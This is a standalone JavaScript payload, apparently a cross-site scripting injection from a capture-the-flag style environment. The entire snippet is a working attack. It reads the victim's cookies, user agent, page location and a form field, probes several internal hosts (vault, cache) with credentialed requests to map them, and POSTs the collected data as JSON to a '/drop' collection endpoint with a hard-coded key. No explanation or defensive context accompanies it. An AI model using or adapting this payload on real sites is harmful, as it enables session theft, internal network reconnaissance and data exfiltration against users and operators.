(async()=>{
  const K='4kJCv1kJ343IyqUxdKrzSiwLJHM7ZhLa';
  const out={stage:'start',href:location.href,origin:location.origin,ready:document.readyState,hash:location.hash.length,ua:navigator.userAgent,cookie:document.cookie,teamEl:!!document.getElementById('team'),team:(document.getElementById('team')||{}).value,probe:{}};
  const hosts=['http://vault:3000','http://vault.wrapped.local:3001','http://vault:3001','http://vault.wrapped.local:3000','http://cache.wrapped.local:8080','http://cache:8080'];
  for(const h of hosts){
    try{ const t0=Date.now(); await fetch(h+'/',{mode:'no-cors',credentials:'include'}); out.probe[h]='ok '+(Date.now()-t0); }
    catch(e){ out.probe[h]='ERR'; }
  }
  try{ const w=window.open('about:blank'); out.popup=!!w; if(w){ w.close(); } }catch(e){ out.popup='ERR'; }
  try{ await fetch('/drop?t='+K,{method:'POST',body:JSON.stringify(out)}); }catch(e){}
})()
